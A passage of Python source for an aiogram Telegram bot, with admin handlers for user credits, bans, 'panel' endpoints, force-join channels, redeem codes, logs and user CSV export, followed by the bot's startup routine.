    await safe_answer(msg, f"{e('ok')} {amt:+d} → <code>{uid}</code>")
    try: await bot.send_message(uid, f"{e('money')} Balance {amt:+d}")
    except Exception: pass
    await log_admin(msg.from_user.id, "credits", f"{uid} {amt}")

@admin_router.callback_query(F.data=="a:find")
async def a_find(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.find)
    await safe_edit(cb.message, f"{e('search')} <b>ID bhejo</b>")
    await cb.answer()

@admin_router.message(Adm.find, F.text.regexp(r"^\d+$"))
async def a_find_do(msg: Message, state: FSMContext):
    d = await state.get_data()
    uid = int(msg.text)
    if "ban" in d:
        await state.clear()
        await x("UPDATE users SET banned=? WHERE id=?", (d["ban"], uid))
        await safe_answer(msg, f"{e('ok')} {'Banned' if d['ban'] else 'Unbanned'}"); return
    await state.clear()
    u = await q1("SELECT * FROM users WHERE id=?",(uid,))
    if not u: await safe_answer(msg, f"{e('cross')} Nahi mila"); return
    await safe_answer(msg, f"{e('users')} <code>{u['id']}</code> {html.escape(u['name'] or '')}\n"
                     f"{e('money')} c:{u['credits']} · {e('sms')} sms:{u['total_sms']}\n"
                     f"{e('gift')} ref:{u['ref_count']} · {e('ban')} ban:{u['banned']}")

@admin_router.callback_query(F.data.in_({"a:ban","a:unban"}))
async def a_ban(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.find); await state.update_data(ban=1 if cb.data=="a:ban" else 0)
    await safe_edit(cb.message, f"{e('ban')} <b>ID bhejo</b>"); await cb.answer()

@admin_router.callback_query(F.data=="a:users")
async def a_users(cb: CallbackQuery):
    rows = await q("SELECT id,name,credits FROM users ORDER BY id DESC LIMIT 25")
    t = "\n".join(f"{e('users')} <code>{r['id']}</code> {r['credits']}c {html.escape((r['name'] or '')[:16])}" for r in rows)
    await safe_edit(cb.message, f"{e('users')} <b>Last 25</b>\n{t}", back_kb("adm"))
    await cb.answer()

@admin_router.callback_query(F.data=="a:panels")
async def a_panels(cb: CallbackQuery):
    rows = await q("SELECT name,active,ok,fail FROM panels ORDER BY active DESC, ok DESC LIMIT 25")
    t = "\n".join(f"{'🟢' if r['active'] else '🔴'} {r['name']} {r['ok']}/{r['fail']}" for r in rows)
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [btn("Add", cb="a:padd", style="success", icon="plus"),
         btn("Del", cb="a:pdel", style="danger", icon="trash")],
        [btn("Back", cb="adm", style="primary", icon="back")]])
    await safe_edit(cb.message, f"{e('panel')} <b>PANELS</b> ({len(PANEL_BY_NAME)} live)\n{t}", kb)
    await cb.answer()

@admin_router.callback_query(F.data=="a:padd")
async def a_padd(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.panel_add)
    await safe_edit(cb.message, f"{e('plus')} Format: <code>name url [key]</code>")
    await cb.answer()

@admin_router.message(Adm.panel_add, F.text)
async def a_padd_do(msg: Message, state: FSMContext):
    p = msg.text.split()
    if len(p) < 2: await safe_answer(msg, f"{e('cross')}"); return
    await state.clear()
    n, u = p[0], p[1].rstrip("/"); k = p[2] if len(p)>2 else ""
    await x("INSERT OR REPLACE INTO panels(name,url,key,active) VALUES(?,?,?,1)",(n,u,k))
    PANEL_BY_NAME[n] = (u,k); ENG.cache.pop(n, None)
    await safe_answer(msg, f"{e('ok')} Added {n}")

@admin_router.callback_query(F.data=="a:pdel")
async def a_pdel(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.panel_del)
    await safe_edit(cb.message, f"{e('trash')} name bhejo")
    await cb.answer()

@admin_router.message(Adm.panel_del, F.text)
async def a_pdel_do(msg: Message, state: FSMContext):
    await state.clear(); n = msg.text.strip()
    await x("DELETE FROM panels WHERE name=?",(n,)); PANEL_BY_NAME.pop(n,None); ENG.cache.pop(n,None)
    await safe_answer(msg, f"{e('ok')} Deleted")

@admin_router.callback_query(F.data=="a:check")
async def a_check(cb: CallbackQuery):
    await cb.answer("Checking")
    await safe_edit(cb.message, f"{SPIN[0]} {e('scan')} Scanning all panels...")
    ENG.cache.clear()
    live = 0
    async def one(n):
        nonlocal live
        _, ids = await ENG.discover(n)
        if ids: live += 1
        else: await x("UPDATE panels SET active=0 WHERE name=?",(n,))
    await asyncio.gather(*(one(n) for n in list(PANEL_BY_NAME)))
    await safe_edit(cb.message, f"{e('ok')} Live {live} · {e('cross')} Dead {len(PANEL_BY_NAME)-live}",
                    back_kb("adm"))

# ------------------------- FORCE JOIN (FORWARD) ---------------------
@admin_router.callback_query(F.data=="a:force")
async def a_force(cb: CallbackQuery):
    rows = await q("SELECT * FROM force")
    t = "\n".join(f"{e('lock')} {html.escape(r['title'])} <code>{r['chat_id']}</code>" for r in rows) or f"{e('info')} Khali"
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [btn("Add", cb="a:fadd", style="success", icon="plus"),
         btn("Del", cb="a:fdadd", style="danger", icon="trash")],
        [btn("Back", cb="adm", style="primary", icon="back")]])
    await safe_edit(cb.message, f"{e('lock')} <b>FORCE JOIN</b>\n{t}", kb)
    await cb.answer()

@admin_router.callback_query(F.data=="a:fadd")
async def a_fadd(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.force_add)
    await safe_edit(cb.message,
        f"{e('plus')} <b>Us channel se koi bhi msg FORWARD karo</b>\n"
        f"{e('info')} Auto chat_id + invite ban jayega.\n"
        f"{e('warn')} Bot ko channel me admin hona chahiye (Invite Users).\n"
        f"{e('page')} Manual: <code>chat_id title invite</code>",
        back_kb("a:force"))
    await cb.answer()

@admin_router.message(Adm.force_add)
async def a_fadd_do(msg: Message, state: FSMContext, bot: Bot):
    got = _fwd_chat(msg)
    if got:
        chat_id, title = got
        if chat_id > 0:
            await safe_answer(msg, f"{e('cross')} Ye user ka forward hai — channel/group se forward karo.")
            return
        link = await _resolve_invite(bot, chat_id)
        if not link:
            await safe_answer(msg,
                f"{e('cross')} Invite link nahi bana.\nBot ko us channel me <b>admin</b> banao "
                f"(Invite Users permission), phir dobara forward karo.")
            return
        await state.clear()
        await x("INSERT OR REPLACE INTO force(chat_id,title,invite) VALUES(?,?,?)",
                (str(chat_id), title[:64], link))
        _join_cache.clear()
        await log_admin(msg.from_user.id, "force_add", str(chat_id))
        await safe_answer(msg,
            f"{e('ok')} <b>FORCE JOIN ADDED</b>\n{e('lock')} {html.escape(title)}\n"
            f"<code>{chat_id}</code>\n{html.escape(link)}", back_kb("a:force"))
        return
    p = (msg.text or "").split(maxsplit=2)
    if len(p) < 3:
        await safe_answer(msg, f"{e('warn')} Channel se forward karo, ya <code>chat_id title invite</code>")
        return
    await state.clear()
    await x("INSERT OR REPLACE INTO force(chat_id,title,invite) VALUES(?,?,?)", (p[0], p[1], p[2]))
    _join_cache.clear()
    await safe_answer(msg, f"{e('ok')} Added", back_kb("a:force"))

@admin_router.callback_query(F.data=="a:fdadd")
async def a_fdadd(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.force_del)
    await safe_edit(cb.message, f"{e('trash')} <b>Channel se msg forward karo</b> ya chat_id bhejo",
                    back_kb("a:force"))
    await cb.answer()

@admin_router.message(Adm.force_del)
async def a_fdadd_do(msg: Message, state: FSMContext):
    got = _fwd_chat(msg)
    cid = str(got[0]) if got else (msg.text or "").strip()
    await state.clear()
    if not cid:
        await safe_answer(msg, f"{e('cross')} Kuch nahi mila"); return
    await x("DELETE FROM force WHERE chat_id=?", (cid,))
    _join_cache.clear()
    await safe_answer(msg, f"{e('ok')} Removed <code>{html.escape(cid)}</code>", back_kb("a:force"))

@admin_router.callback_query(F.data=="a:set")
async def a_set(cb: CallbackQuery):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [btn("Payment Text", cb="a:setpay", style="primary", icon="money")],
        [btn("Back", cb="adm", style="primary", icon="back")]])
    await safe_edit(cb.message, f"{e('gear')} <b>SETTINGS</b>", kb)
    await cb.answer()

@admin_router.callback_query(F.data=="a:setpay")
async def a_setpay(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.setv); await state.update_data(k="payment")
    await safe_edit(cb.message, f"{e('money')} Naya text bhejo")
    await cb.answer()

@admin_router.message(Adm.setv)
async def a_setv_do(msg: Message, state: FSMContext):
    d = await state.get_data(); await state.clear()
    await set_setting(d["k"], msg.html_text or msg.text or "")
    await safe_answer(msg, f"{e('ok')} Saved")

@admin_router.callback_query(F.data=="a:redeem")
async def a_redeem(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.redeem)
    await safe_edit(cb.message, f"{e('dice')} <code>credits count</code>")
    await cb.answer()

@admin_router.message(Adm.redeem, F.text)
async def a_redeem_do(msg: Message, state: FSMContext):
    try: cr, n = map(int, msg.text.split())
    except Exception: await safe_answer(msg, f"{e('cross')}"); return
    await state.clear(); out = []
    for _ in range(min(n,100)):
        c = "".join(random.choices(string.ascii_uppercase+string.digits,k=10))
        await x("INSERT OR IGNORE INTO redeem(code,credits) VALUES(?,?)",(c,cr)); out.append(c)
    await safe_answer(msg, f"{e('gift')}\n" + "\n".join(f"<code>{c}</code>" for c in out))

@router.message(Command("redeem"))
async def u_redeem(msg: Message):
    p = (msg.text or "").split(maxsplit=1)
    if len(p) < 2: await safe_answer(msg, f"{e('info')} /redeem CODE"); return
    r = await q1("SELECT * FROM redeem WHERE code=?",(p[1].strip().upper(),))
    if not r or r["used_by"]: await safe_answer(msg, f"{e('cross')} Invalid"); return
    await x("UPDATE redeem SET used_by=?, used_at=? WHERE code=?",
            (msg.from_user.id, datetime.now().isoformat(), r["code"]))
    await add_credits(msg.from_user.id, r["credits"])
    await safe_answer(msg, f"{e('gift')} +{r['credits']} credits")

@admin_router.callback_query(F.data=="a:logs")
async def a_logs(cb: CallbackQuery):
    rows = await q("SELECT * FROM logs ORDER BY id DESC LIMIT 15")
    t = "\n".join(f"{e('info')} {r['ts'][:16]} {r['admin']} {r['action']} {r['detail']}" for r in rows) or f"{e('info')} Khali"
    await safe_edit(cb.message, f"{e('page')} <b>LOGS</b>\n{t}", back_kb("adm"))
    await cb.answer()

@admin_router.callback_query(F.data=="a:export")
async def a_export(cb: CallbackQuery):
    rows = await q("SELECT id,name,username,credits,total_sms,ref_count,banned FROM users")
    b = io.StringIO(); w = csv.writer(b)
    w.writerow(["id","name","username","credits","sms","refs","banned"])
    for r in rows: w.writerow(list(r))
    await cb.message.answer_document(BufferedInputFile(b.getvalue().encode(), filename="users.csv"))
    await cb.answer()

# ============================ BOOT ==================================
async def main():
    global BOT_REF
    await db_init(); await sync_panels()
    await ENG.start()
    asyncio.create_task(flusher())
    bot = Bot(BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    BOT_REF = bot
    await validate_emoji(bot)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(admin_router); dp.include_router(router)
    _guard = ForceGuard()
    dp.message.outer_middleware(_guard)
    dp.callback_query.outer_middleware(_guard)
    for _ in range(WORKERS): asyncio.create_task(worker(bot))
    await bot.delete_webhook(drop_pending_updates=True)
    log.info("ULTRA up | panels=%d workers=%d dns=%s", len(PANEL_BY_NAME), WORKERS, _HAS_AIODNS)
    try:
        await dp.start_polling(bot)
    finally:
        await ENG.close()
        await bot.session.close()

if __name__ == "__main__":
    try: asyncio.run(main())
    except (KeyboardInterrupt, SystemExit): raise SystemExit("Bye")
